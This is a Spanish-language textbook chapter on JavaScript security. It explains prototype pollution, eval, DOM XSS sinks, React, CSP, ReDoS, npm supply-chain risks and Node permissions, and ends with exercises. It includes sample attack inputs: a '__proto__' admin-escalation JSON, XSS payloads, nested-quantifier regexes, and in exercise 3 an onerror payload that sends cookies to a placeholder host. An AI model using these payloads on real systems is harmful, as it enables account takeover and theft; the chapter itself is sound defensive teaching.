# Seguridad en JavaScript

JavaScript tiene una superficie de ataque peculiar: casi todo se puede modificar en tiempo de ejecución (incluido el prototipo del que heredan todos los objetos), puede convertir texto en código, en el navegador escribe en un documento que el usuario ve y en el servidor arrastra cientos de dependencias escritas por desconocidos que se ejecutan con todos tus permisos. Cada una de esas características tiene su clase de fallo, y todas siguen apareciendo en código real, también en el que te propone una IA.

Este capítulo recorre esos fallos desde el mecanismo: por qué una clave `"__proto__"` en un JSON puede dar permisos de administrador a cualquiera, qué hace `eval` con tus variables, qué funciones del DOM son peligrosas y qué te ahorra React, por qué una expresión regular puede parar un servidor, cómo se cuela código por `npm install` y qué puede (y qué no) el modelo de permisos de Node.

Todos estos fallos tienen la misma forma: un dato que controla otra persona (el cuerpo de una petición, la URL, `postMessage`, una API de terceros, la salida de un modelo de lenguaje) llega a un **sumidero** (*sink*) que lo interpreta como algo más que un dato: código, HTML, rutas dentro de tus objetos o trabajo para el motor. Validar en la frontera, como haces con Pydantic en FastAPI, ayuda; la defensa de verdad es que el sumidero no pueda malinterpretarlo.

## Prototype pollution: cómo se contamina un prototipo

Si un objeto no tiene una propiedad propia, el motor la busca en su `[[Prototype]]`, y así hasta `Object.prototype` (capítulo 8). Por tanto, **una propiedad añadida a `Object.prototype` aparece en todos los objetos del programa** que no la tengan como propia. Quien consiga escribir ahí cambia el comportamiento de código que ni siquiera ha visto.

La puerta es el accesor `__proto__`: `Object.prototype.__proto__` es un *getter*/*setter* (anexo B de la especificación) que lee y cambia el prototipo. Fíjate en la diferencia entre **crear** una clave `"__proto__"` y **asignarla**:

```js
const desdeJson = JSON.parse('{"__proto__": {"admin": true}}');
console.log(Object.keys(desdeJson)); // => [ '__proto__' ]
console.log(desdeJson.admin); // => undefined

const literal = { __proto__: { admin: true } };
console.log(Object.keys(literal)); // => []
console.log(literal.admin); // => true
```

`JSON.parse` crea cada clave con la operación `CreateDataProperty`, que define una propiedad propia: el resultado tiene una clave llamada `"__proto__"` y su prototipo sigue siendo `Object.prototype`. En un literal, `__proto__: valor` es sintaxis especial que fija el prototipo. El JSON trae algo inofensivo; el problema aparece cuando alguien **copia** esa clave con una asignación normal (la operación `[[Set]]`): `destino["__proto__"] = algo` no crea una propiedad, sino que llama al *setter* heredado.

El caso clásico es un `merge` recursivo, el que combina la configuración por defecto con la del usuario:

```js
function merge(destino, origen) {
  for (const clave of Object.keys(origen)) {
    const valor = origen[clave];
    if (typeof valor === "object" && valor !== null) {
      if (typeof destino[clave] !== "object" || destino[clave] === null) destino[clave] = {};
      merge(destino[clave], valor);
    } else {
      destino[clave] = valor;
    }
  }
  return destino;
}

const cuerpo = JSON.parse('{"tema": "oscuro", "__proto__": {"admin": true}}');
const preferencias = merge({}, cuerpo);
console.log(preferencias.tema); // => oscuro

const otroUsuario = {};
console.log(otroUsuario.admin); // => true
```

Sigue la recursión: con la clave `"__proto__"`, `destino["__proto__"]` no es una propiedad propia, así que el *getter* heredado devuelve `Object.prototype`. Es un objeto, `merge` entra en él y hace `Object.prototype.admin = true`. Desde ese momento, **cualquier** objeto del proceso tiene `admin`, y en un servidor ese proceso atiende a todos los usuarios.

Hay una segunda ruta sin `__proto__`: todo objeto hereda `constructor` (que apunta a `Object`), y `Object.prototype` es su `prototype`. Un JSON como `{"constructor": {"prototype": {"admin": true}}}` llega al mismo sitio con un `merge` que también entre en funciones. Filtrar solo la cadena `"__proto__"` no basta.

!!! nota "Object.assign y spread no son iguales"
    `Object.assign(destino, origen)` copia con `[[Set]]`, así que una clave propia `"__proto__"` del origen **cambia el prototipo de `destino`** (solo el de ese objeto). El *spread* `{ ...origen }` y `structuredClone` usan `CreateDataProperty` y la copian como propiedad propia, sin efectos. Una operación distinta de la especificación cambia el resultado de seguridad.

## De una propiedad heredada a una vulnerabilidad

Contaminar `Object.prototype` solo es grave si algún código **lee** una propiedad que el objeto no tiene y decide algo con ella. A ese código se le llama *gadget*, y abunda: `if (opciones.admin)`, `opciones.shell ?? false`, `if (usuario.verificado)`.

```js
Object.prototype.esAdmin = true; // lo que habría dejado un merge vulnerable

function puedeBorrar(usuario) {
  return usuario.esAdmin === true;
}

const visitante = JSON.parse('{"nombre": "Ana"}');
console.log(puedeBorrar(visitante)); // => true
console.log(Object.hasOwn(visitante, "esAdmin")); // => false
```

Ha habido casos así en librerías muy usadas (`merge` de lodash, `jQuery.extend` profundo), y en Node, cadenas de *gadgets* que acaban ejecutando código. El patrón que tienes que reconocer es **escribir en un objeto con claves que vienen del usuario**: `obj[claveDelUsuario] = valor`, sobre todo si es recursivo ("deep merge", "set by path").

En Python no te pasaría: un `dict` no tiene prototipo. En JavaScript, el objeto literal es a la vez diccionario y objeto con herencia (capítulo 4).

## Defensas contra la contaminación de prototipos

**Estructuras sin prototipo para claves arbitrarias.** `Map` guarda las claves como datos, no como propiedades. Si necesitas un objeto, `Object.create(null)` no tiene `[[Prototype]]`: no hereda el *setter* `__proto__` ni propiedades contaminadas.

```js
const diccionario = Object.create(null);
diccionario["__proto__"] = "un valor cualquiera";
console.log(Object.keys(diccionario)); // => [ '__proto__' ]
console.log(Object.getPrototypeOf(diccionario)); // => null

const mapa = new Map([["__proto__", 1], ["constructor", 2]]);
console.log(mapa.get("constructor")); // => 2
console.log(({}).polucion); // => undefined
```

**Comprueba propiedades propias.** `Object.hasOwn(obj, clave)` (ES2022) solo mira las propias; `clave in obj` y `obj[clave]` recorren la cadena. En un `for…in`, que también recorre lo heredado, es imprescindible; mejor usa `Object.keys` u `Object.entries`.

**Filtra claves** en las funciones que escriben por ruta: rechaza `"__proto__"`, `"constructor"` y `"prototype"`, y no entres en valores que no sean objetos planos.

**Congela el prototipo.** `Object.freeze(Object.prototype)` al arrancar hace que escribir en él falle (en modo estricto, y los módulos ESM lo son, con `TypeError`). Rompe librerías antiguas que añaden métodos a los prototipos; pruébalo antes.

**Desactiva `__proto__` en Node.** `--disable-proto=delete` elimina el accesor (con `--disable-proto=throw`, usarlo lanza un error con código `ERR_PROTO_ACCESS`). Sin él, el `merge` vulnerable crea una propiedad propia en vez de entrar en el prototipo:

```js
// node: --disable-proto=delete
console.log("__proto__" in {}); // => false

function merge(destino, origen) {
  for (const [clave, valor] of Object.entries(origen)) {
    if (typeof valor === "object" && valor !== null) {
      if (typeof destino[clave] !== "object" || destino[clave] === null) destino[clave] = {};
      merge(destino[clave], valor);
    } else {
      destino[clave] = valor;
    }
  }
  return destino;
}

const resultado = merge({}, JSON.parse('{"__proto__": {"admin": true}}'));
console.log(({}).admin); // => undefined
console.log(Object.keys(resultado)); // => [ '__proto__' ]
```

`Object.getPrototypeOf` y `Object.setPrototypeOf` siguen funcionando: son la vía estándar y no se activan con una clave de un JSON. La ruta `constructor.prototype` sigue abierta, así que esta opción no sustituye a filtrar claves. Igual en Node 24 y 26.

## eval, new Function y with

`eval(texto)` compila y ejecuta `texto`. Si contiene algo del usuario, el usuario ejecuta lo que quiera con los permisos de tu proceso. Además afecta a los ámbitos y al motor.

La especificación distingue el **eval directo** (una llamada escrita literalmente `eval(...)`), que se ejecuta en el ámbito léxico de quien lo llama y ve sus variables locales, del **indirecto** (`(0, eval)(...)`, `const e = eval; e(...)`), que se ejecuta en el ámbito global. `new Function("cuerpo")` también crea la función en el ámbito global:

```js
var deModulo = "módulo";
function prueba() {
  const local = "secreto";
  return [
    eval("typeof local"),
    (0, eval)("typeof local"),
    new Function("return typeof local")(),
    (0, eval)("typeof deModulo"),
  ];
}
console.log(prueba()); // => [ 'string', 'undefined', 'undefined', 'undefined' ]
```

La última tiene trampa: en un módulo ESM, un `var` del nivel superior pertenece al ámbito del módulo, no al objeto global (capítulo 10), así que el eval indirecto no lo ve.

Que el eval directo vea las variables locales tiene un coste en V8. Normalmente solo las variables capturadas por *closures* van a un *Context* en el *heap* (capítulo 6); con un `eval` directo, cualquiera puede usarse desde el texto, así que V8 las mantiene todas accesibles por nombre y renuncia a optimizaciones. Es un detalle de implementación, pero explica que los linters lo prohíban: además de peligroso, es lento.

`with (obj) { … }` añade un objeto como ámbito: los nombres del bloque se buscan primero como propiedades de `obj`, y es imposible saber estáticamente a qué se refiere cada uno. Está **prohibido en modo estricto**: en un módulo o una clase es un `SyntaxError`.

Casi siempre hay alternativa (`JSON.parse`, un `Map` de funciones, un analizador pequeño). En el navegador, `setTimeout("código")` con una cadena es otro `eval`. En Node, `--disallow-code-generation-from-strings` hace que `eval` y `new Function` lancen `EvalError`:

```js
// node: --disallow-code-generation-from-strings
try {
  eval("1 + 1");
} catch (error) {
  console.log(error.name); // => EvalError
}
try {
  new Function("return 1");
} catch (error) {
  console.log(error instanceof EvalError); // => true
}
console.log(JSON.parse("[1, 2]")); // => [ 1, 2 ]
```

Si tu servidor no genera código (comprueba que tus librerías de plantillas o validación tampoco), es una barrera barata.

## XSS desde JavaScript: los sumideros del DOM

El *cross-site scripting* (XSS) es que una página ejecute código del atacante con el origen de la víctima, con acceso a sus cookies y a `localStorage`. En una SPA, lo frecuente es el **XSS basado en el DOM**: tu propio JavaScript mete un dato en un sumidero.

```javascript
const nombre = new URLSearchParams(location.search).get("nombre");

saludo.innerHTML = `Hola, ${nombre}`;        // HTML: <img src=x onerror=...> se ejecuta
saludo.insertAdjacentHTML("beforeend", nombre); document.write(nombre); // HTML
enlace.href = nombre;                        // "javascript:alert(1)" se ejecuta al hacer clic
iframe.srcdoc = nombre;                      // un documento HTML entero
setTimeout(nombre, 0); new Function(nombre); // código

saludo.textContent = `Hola, ${nombre}`;      // seguro: siempre es texto
```

`innerHTML` **no ejecuta** las etiquetas `<script>` que insertas (lo dice la especificación HTML), y eso da una falsa sensación de seguridad: los atributos de eventos sí se ejecutan, y `<img src=x onerror="…">` dispara el código en cuanto falla la imagen. "Quitar los `<script>`" no es sanear.

La regla: **texto con `textContent`; URLs con el esquema validado** (`new URL(valor, location.href).protocol` debe ser `https:` o `http:`); **HTML del usuario, por un saneador probado** como DOMPurify, nunca por expresiones regulares propias.

## Lo que hace React por ti

React elimina la mayoría de sumideros de HTML porque nunca construye HTML con cadenas: crea nodos y asigna el texto de los hijos como texto. `<p>{comentario}</p>` muestra los caracteres de `<img onerror=…>`; no se ejecuta nada. Igual con los valores de los atributos. Lo que **no** cubre:

- `dangerouslySetInnerHTML={{ __html: valor }}` es literalmente `innerHTML`, con un nombre que llama la atención en una revisión.
- Las URLs: `<a href={perfil.web}>` con `"javascript:…"` es un XSS. Las versiones recientes de React sustituyen esas URLs por una que lanza un error, pero valida el esquema tú: el dato puede acabar en un `window.open`.
- `ref.current.innerHTML = …` en un `useEffect` se salta todo lo anterior.

## Trusted Types y CSP

La **Content Security Policy** (CSP) es una cabecera con la que el servidor dice al navegador qué puede ejecutar la página: la segunda línea de defensa si se te escapa un XSS.

```text
Content-Security-Policy: default-src 'self'; script-src 'self' 'nonce-r4nd0m'; object-src 'none'; base-uri 'none'
```

Sin `'unsafe-inline'`, los manejadores en línea (`onerror="…"`) y los `<script>` sin el *nonce* correcto no se ejecutan; sin `'unsafe-eval'`, `eval` y `new Function` fallan. El *nonce* es un valor aleatorio nuevo en cada respuesta, en la cabecera y en tus propios `<script nonce="…">`, que el atacante no puede adivinar. Una lista de dominios es más débil: cualquier dominio permitido que sirva JavaScript controlable es una puerta.

**Trusted Types** ataca el sumidero. Con la directiva `require-trusted-types-for 'script'`, el navegador rechaza cadenas en `innerHTML`, `script.src`, `eval`…: solo admite objetos `TrustedHTML`, `TrustedScript` o `TrustedScriptURL` creados por una **política** que tú defines:

```javascript
const politica = trustedTypes.createPolicy("saneado", {
  createHTML: (entrada) => DOMPurify.sanitize(entrada),
});

elemento.innerHTML = politica.createHTML(comentario); // pasa por la política
elemento.innerHTML = comentario;                      // TypeError con la CSP activa
```

El código peligroso queda en unas pocas políticas revisables. Chrome lo soporta desde la 83; Firefox lo activó en la 148 y Safari en la 26, así que desde febrero de 2026 es *Baseline* (consulta MDN si te importa una versión concreta).

## ReDoS: cuando una expresión regular para el servidor

El mecanismo está en el capítulo 20: Irregexp, el motor de expresiones regulares de V8, usa **retroceso** (*backtracking*), como el `re` de Python, y con cuantificadores anidados sobre lo mismo, como `/^(a+)+$/`, los repartos posibles de la cadena crecen de forma exponencial; si la cadena **no** encaja, el motor los prueba todos. Cada carácter más duplica el tiempo, y unas decenas bastan para minutos de CPU.

Para la seguridad importa dónde se ejecuta eso. En Node es letal: el bucle de eventos es un solo hilo (capítulo 14), y mientras la expresión trabaja **no se atiende ninguna otra petición**. Una sola petición con un campo de 30 caracteres bien elegidos deja el servicio sin responder, sin necesidad de una avalancha de tráfico. El sumidero aquí es la propia expresión, y el dato peligroso puede ser cualquier texto que la alcance: un correo, una cabecera `User-Agent`, un nombre de fichero.

Defensas: evitar cuantificadores anidados y alternativas solapadas (`(a|a)*`, `(\w+\s?)*`), limitar la longitud de la entrada **antes** de aplicar la expresión y no construir expresiones con texto del usuario sin `RegExp.escape` (ES2025, en Node 24 y 26): sin escapar, el usuario elige la expresión entera. Para expresiones que no controlas, V8 tiene un motor lineal experimental, sin retroceso, que se activa con `--enable-experimental-regexp-engine` y la bandera `l` (capítulo 20). Y en las revisiones, desconfía de las expresiones largas copiadas de internet o generadas por una IA para validar correos o URLs: son las candidatas habituales.

## La cadena de suministro de npm

`npm install` es, por diseño, **ejecutar código de desconocidos**. Un paquete puede declarar *scripts* de ciclo de vida (`preinstall`, `install`, `postinstall`) que npm ejecuta al instalar, con tus permisos, en tu portátil o en el CI, antes de que importes una línea.

Los ataques habituales:

- **Cuentas comprometidas**: alguien roba el token de un mantenedor y publica una versión maliciosa de un paquete legítimo (en 2025 hubo campañas que se propagaban solas robando más tokens).
- ***Typosquatting***: nombres casi iguales a los populares (`reactt`, `lodahs`). Los asistentes de IA añaden una variante: inventan nombres plausibles que no existen, y alguien los registra (*slopsquatting*).
- **Confusión de dependencias**: un paquete público con el nombre de uno privado de tu empresa y una versión más alta.

Lo que puedes hacer:

- **Lockfile y `npm ci`.** `package-lock.json` fija la versión y el *hash* de integridad de cada paquete del árbol; `npm ci` instala exactamente eso y falla si no cuadra con `package.json`.
- **Sin *scripts* de instalación.** `npm ci --ignore-scripts` (o `ignore-scripts=true` en `.npmrc`) no ejecuta ninguno. Para los que los necesitan (binarios nativos), el npm que traen Node 26 (11.20) y Node 24 (11.19) admite el campo `allowScripts` de `package.json`, que lista qué dependencias pueden ejecutarlos, y `strict-allow-scripts=true` convierte en error cualquier *script* no revisado (por defecto solo avisa).
- **Espera antes de instalar versiones nuevas.** `min-release-age=3` en `.npmrc` ignora las publicadas hace menos de tres días: da tiempo a que se detecte y retire una versión maliciosa, algo que suele pasar en horas o pocos días.
- **`npm audit`** avisa de vulnerabilidades **conocidas**; no detecta lo nuevo y da falsos positivos. Es una alarma, no una garantía.
- **Menos dependencias**: mira antes si Node o el navegador ya lo traen (`structuredClone`, `fetch`, `util.parseArgs`, `node:test`).

## El modelo de permisos de Node

Con `--permission`, Node prohíbe todo lo que toca el sistema salvo lo que concedas con `--allow-*`. Apareció en Node 20 y es estable desde la 22.13 y la 23.5. En las dos versiones de referencia:

| Opción | Node 24 | Node 26 |
|---|---|---|
| `--allow-fs-read`, `--allow-fs-write` (rutas, `*`) | sí | sí |
| `--allow-child-process`, `--allow-worker`, `--allow-addons`, `--allow-wasi` | sí | sí |
| `--allow-net` | no existe: la red **no** se restringe | sí (experimental): sin ella, la red se deniega |
| `--permission-audit` (avisa en vez de denegar) | sí | sí |

Con lectura libre y escritura solo en el directorio actual:

```js
// node: --permission --allow-fs-read=* --allow-fs-write=.
import { writeFileSync } from "node:fs";
import { execFileSync } from "node:child_process";
import { resolve } from "node:path";

console.log(process.permission.has("fs.write", resolve("informe.txt"))); // => true
console.log(process.permission.has("fs.write", "/etc/passwd")); // => false
writeFileSync("informe.txt", "permitido");

try {
  writeFileSync("../fuera.txt", "no");
} catch (error) {
  console.log(error.code, error.permission); // => ERR_ACCESS_DENIED FileSystemWrite
}
try {
  execFileSync("ls");
} catch (error) {
  console.log(error.permission); // => ChildProcess
}
```

Con `--permission-audit` las operaciones se permiten y cada fallo se publica en un canal de `diagnostics_channel` (`node:permission-model:fs`, `node:permission-model:child`…): así averiguas qué necesita tu aplicación antes de activar el modo estricto.

La documentación de Node lo deja claro: es un **cinturón de seguridad para código confiable**, no una barrera contra código malicioso. Los enlaces simbólicos se siguen aunque apunten fuera de lo permitido, los descriptores de fichero ya abiertos no se vuelven a comprobar y un *worker* con `execArgv` explícito no hereda las restricciones. Limita el daño de un fallo; para ejecutar código ajeno necesitas aislamiento del sistema operativo (un contenedor sin privilegios).

## Revisar código generado por IA con estos ojos

Los asistentes reproducen los patrones más frecuentes de su entrenamiento, y muchos son inseguros por antiguos o por cortos. Busca: `obj[clave] = …` con claves de fuera (sobre todo en *merge* o *set by path*: ¿qué pasa con `__proto__`?, ¿no sería mejor un `Map`?); campos opcionales leídos sin `Object.hasOwn` ni esquema; `innerHTML` o `dangerouslySetInnerHTML` con algo que no sea una constante y `href` sin validar el esquema; `eval` o `new Function` "solo para una fórmula"; expresiones regulares con cuantificadores anidados; dependencias cuyo nombre no has comprobado; secretos en el cliente (todo lo que entra en el *bundle*, también las variables `VITE_*`, capítulo 23, lo puede leer cualquiera), y rutas de fichero con datos del usuario sin comprobar que quedan dentro del directorio previsto.

## Resumen

- El fallo de todo el capítulo: un dato de fuera llega a un **sumidero** que lo interpreta.
- ***Prototype pollution***: `JSON.parse` crea una clave propia `"__proto__"`; un `merge` que la copia con `[[Set]]` escribe en `Object.prototype`, que heredan todos. Defensas: `Map` u `Object.create(null)`, `Object.hasOwn`, filtrar claves (también `constructor`), congelar el prototipo y `--disable-proto`.
- `eval` directo ve el ámbito local y frena a V8; el indirecto y `new Function` usan el global; `with` no existe en modo estricto.
- XSS: `textContent`, validar esquemas de URL y sanear el HTML. React escapa texto y atributos, pero no `dangerouslySetInnerHTML` ni las `ref`. CSP con *nonce* y Trusted Types son la segunda línea.
- ReDoS: el retroceso es exponencial con cuantificadores anidados y en Node bloquea el bucle para todos.
- npm: lockfile y `npm ci`, `--ignore-scripts` o `allowScripts`, `min-release-age` y menos dependencias.
- `--permission` limita ficheros, procesos y *workers* (la red, solo en Node 26); es un cinturón, no un *sandbox*.

## Ejercicios

<details class="ej" markdown="1">
<summary>1. ¿Por qué <code>JSON.parse('{"__proto__": {"x": 1}}')</code> no contamina nada y <code>Object.assign({}, eso)</code> sí cambia algo?</summary>

`JSON.parse` crea las claves con `CreateDataProperty`: el resultado tiene una propiedad propia llamada `"__proto__"`. `Object.assign` copia con `[[Set]]`: `destino["__proto__"] = valor` no encuentra una propiedad propia, sube por la cadena, encuentra el *setter* de `Object.prototype` y lo llama, así que el prototipo de `destino` pasa a ser `{ x: 1 }`.

```js
const datos = JSON.parse('{"__proto__": {"x": 1}}');
const copia = Object.assign({}, datos);
console.log(copia.x, Object.keys(copia)); // => 1 []
console.log(({}).x); // => undefined
console.log({ ...datos }.x); // => undefined
```

Solo cambia `copia`. Para llegar a `Object.prototype` hace falta un nivel más, como en el `merge` recursivo, donde `destino["__proto__"]` se **lee** (y devuelve `Object.prototype`) antes de escribir dentro.
</details>

<details class="ej" markdown="1">
<summary>2. Escribe un <code>setPorRuta(obj, "a.b.c", valor)</code> que no sirva para contaminar prototipos</summary>

Rechaza las claves peligrosas, crea los intermedios sin prototipo y no entres en lo heredado:

```js
const PROHIBIDAS = new Set(["__proto__", "constructor", "prototype"]);

function setPorRuta(obj, ruta, valor) {
  const claves = ruta.split(".");
  if (claves.some((clave) => PROHIBIDAS.has(clave))) throw new Error(`ruta no permitida: ${ruta}`);
  let actual = obj;
  for (const clave of claves.slice(0, -1)) {
    if (!Object.hasOwn(actual, clave) || typeof actual[clave] !== "object" || actual[clave] === null) {
      actual[clave] = Object.create(null);
    }
    actual = actual[clave];
  }
  actual[claves.at(-1)] = valor;
  return obj;
}

const config = setPorRuta({}, "bd.pool.tamano", 10);
console.log(config.bd.pool.tamano); // => 10
for (const mala of ["__proto__.admin", "constructor.prototype.admin", "a.__proto__.x"]) {
  try {
    setPorRuta({}, mala, true);
  } catch (error) {
    console.log(error.message.startsWith("ruta no permitida")); // => true
  }
}
console.log(({}).admin); // => undefined
```

Sin `Object.hasOwn`, entraría en propiedades heredadas como `toString`. `Object.create(null)` es la red por si se escapa una clave.
</details>

<details class="ej" markdown="1">
<summary>3. Una IA te propone este componente de React. ¿Qué problemas tiene?</summary>

```javascript
function Perfil({ usuario }) {
  const bio = marked.parse(usuario.bio);           // Markdown → HTML
  return (
    <div>
      <a href={usuario.web}>Web</a>
      <div dangerouslySetInnerHTML={{ __html: bio }} />
    </div>
  );
}
```

Dos sumideros con datos del usuario. `marked` deja pasar el HTML en bruto que admite Markdown, así que una bio con `<img src=x onerror="fetch('//malo/?c='+document.cookie)">` se ejecuta en el navegador de cualquiera que vea el perfil: un XSS almacenado. Arreglo: `DOMPurify.sanitize(marked.parse(usuario.bio))`, o un renderizador de Markdown que produzca elementos de React sin pasar por HTML.

`href={usuario.web}` acepta `javascript:…`. React reciente lo bloquea, pero valida tú: `const url = URL.parse(usuario.web); const segura = url && ["https:", "http:"].includes(url.protocol) ? url.href : undefined;`. Y como segunda línea, una CSP con *nonce*: el `onerror` en línea no se ejecutaría aunque se escapase.
</details>
